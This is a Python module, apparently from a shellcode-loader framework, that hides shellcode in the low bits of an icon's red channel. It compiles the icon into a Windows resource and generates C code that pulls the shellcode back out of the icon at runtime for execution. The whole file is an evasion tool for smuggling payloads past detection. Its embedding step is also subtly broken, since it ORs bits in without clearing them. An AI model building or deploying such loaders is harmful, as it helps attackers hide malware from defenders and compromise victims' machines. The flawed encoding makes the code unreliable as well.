import random
import string
from c.utils.formatters import *
import subprocess
from common.utils.argumentparser import ArgumentParser
from PIL import Image
import numpy as np

class iconlsb:

    def __init__(self, shellcode: str | bytes | list[str], arguments: dict) -> None:
        self.name = ''.join(random.SystemRandom().choice(string.ascii_lowercase) for _ in range(16))
        parser = ArgumentParser(modulename=self.__class__.__name__)
        parser.add_argument(name='icon', default='', help='Image file to use as icon', choices={})
        self.args = parser.parse_args(arguments)
        self.shellcodeLength = len(shellcode)

        if self.args['icon'] == '':
            print("Requires 256x256 icon file")
            exit(0)

        img = Image.open(self.args['icon'])
        img_array = np.array(img)
        for i in range(0, len(shellcode)):
            bits = bin(shellcode[i])[2:].zfill(8)
            for j in range(0, 8):
                img_array[i//32][(i%32) * 8 + j][0] = img_array[i//32][(i%32) * 8 + j][0] | int(bits[j])
        img = Image.frombytes("RGBA", (256, 256), bytes(img_array))
        img.save("/tmp/output.ico", format="ICO", bitmap_format="bmp", sizes=[(16, 16), (32, 32), (64, 64), (128, 128), (256, 256)])
        self.datatype = 'unsigned char *'
        open('/tmp/resource.bin', 'wb').write(shellcode)
        open('/tmp/resource.rc', 'w').write(f'1 ICON "/tmp/output.ico"')
        subprocess.run(['x86_64-w64-mingw32-windres','/tmp/resource.rc','-o','/tmp/resource.o'])

    def imports(self) -> list[str]:
        return []

    def compilerOptions(self) -> list[str]:
        return ['/tmp/resource.o']

    def transformer(self, shellcodestring: str) -> str:
        return shellcodestring.format(shellcode=f'(const {self.datatype}){self.name}()')

    def codeblock(self) -> str:
        codeblock = f"""
#pragma pack(push, 2)
typedef struct {{
    BYTE  bWidth;        // 0 == 256
    BYTE  bHeight;       // 0 == 256
    BYTE  bColorCount;
    BYTE  bReserved;
    WORD  wPlanes;
    WORD  wBitCount;
    DWORD dwBytesInRes;
    WORD  nId;           // ID of the RT_ICON resource holding the image
}} GRPICONDIRENTRY;

typedef struct {{
    WORD idReserved;
    WORD idType;         // 1 = icon
    WORD idCount;
    GRPICONDIRENTRY idEntries[1];
}} GRPICONDIR;
#pragma pack(pop)

static BOOL DibRed(const BYTE *data, DWORD size, BYTE *red)
{{
    if (size < sizeof(BITMAPINFOHEADER)) return FALSE;
    const BITMAPINFOHEADER *bih = (const BITMAPINFOHEADER *)data;
    int w = bih->biWidth, h = bih->biHeight / 2, bpp = bih->biBitCount;  // height includes AND mask
    if (w != 256 || h != 256 || bih->biCompression != BI_RGB) return FALSE;

    DWORD nColors = bpp <= 8 ? (bih->biClrUsed ? bih->biClrUsed : 1u << bpp) : 0;
    const RGBQUAD *pal = (const RGBQUAD *)(data + bih->biSize);
    const BYTE *px = (const BYTE *)(pal + nColors);
    DWORD stride = ((w * bpp + 31) / 32) * 4;
    if ((DWORD)(px - data) + stride * h > size) return FALSE;

    for (int y = 0; y < h; y++) {{
        const BYTE *row = px + (DWORD)(h - 1 - y) * stride;   // flip to top-down
        for (int x = 0; x < w; x++) {{
            DWORD idx;
            switch (bpp) {{
            case 32: red[y * w + x] = row[x * 4 + 2]; continue;
            case 24: red[y * w + x] = row[x * 3 + 2]; continue;
            case 8:  idx = row[x]; break;
            case 4:  idx = (row[x / 2] >> ((x & 1) ? 0 : 4)) & 0x0F; break;
            case 1:  idx = (row[x / 8] >> (7 - (x & 7))) & 1; break;
            default: return FALSE;                             // 16bpp etc.: not handled
            }}
            red[y * w + x] = idx < nColors ? pal[idx].rgbRed : 0;
        }}
    }}
    return TRUE;
}}

const unsigned char * {self.name}(){{

    HRSRC hGrp = FindResourceW(NULL, MAKEINTRESOURCEW(1), (LPCWSTR)RT_GROUP_ICON);
    HGLOBAL hg = LoadResource(NULL, hGrp);
    const GRPICONDIR *dir = (const GRPICONDIR *)LockResource(hg);
    int best = -1;
    for (int i = 0; i < dir->idCount; i++) {{
        const GRPICONDIRENTRY *e = &dir->idEntries[i];
        if (e->bWidth == 0 && e->bHeight == 0 &&
            (best < 0 || e->wBitCount > dir->idEntries[best].wBitCount))
            best = i;                       // 256x256, prefer highest bit depth
    }}
    HRSRC hIco = FindResourceW(NULL, MAKEINTRESOURCEW(dir->idEntries[best].nId), (LPCWSTR)RT_ICON);
    HGLOBAL hi = LoadResource(NULL, hIco);
    int outSize = SizeofResource(NULL, hIco);
    unsigned char *img_bytes = (const BYTE *)LockResource(hi);
    unsigned char pixel_array[65536];
    DibRed(img_bytes, outSize, pixel_array);
 
    unsigned char * shellcode = calloc({self.shellcodeLength}, sizeof(unsigned char));

    for (int i = 0; i < {self.shellcodeLength}; i++){{
        for (int j = 0; j < 8; j++){{
            shellcode[i] += (pixel_array[i*8 + j] & 1) << (7 - j);
        }}
    }}    

    return shellcode;

}}
"""

        return codeblock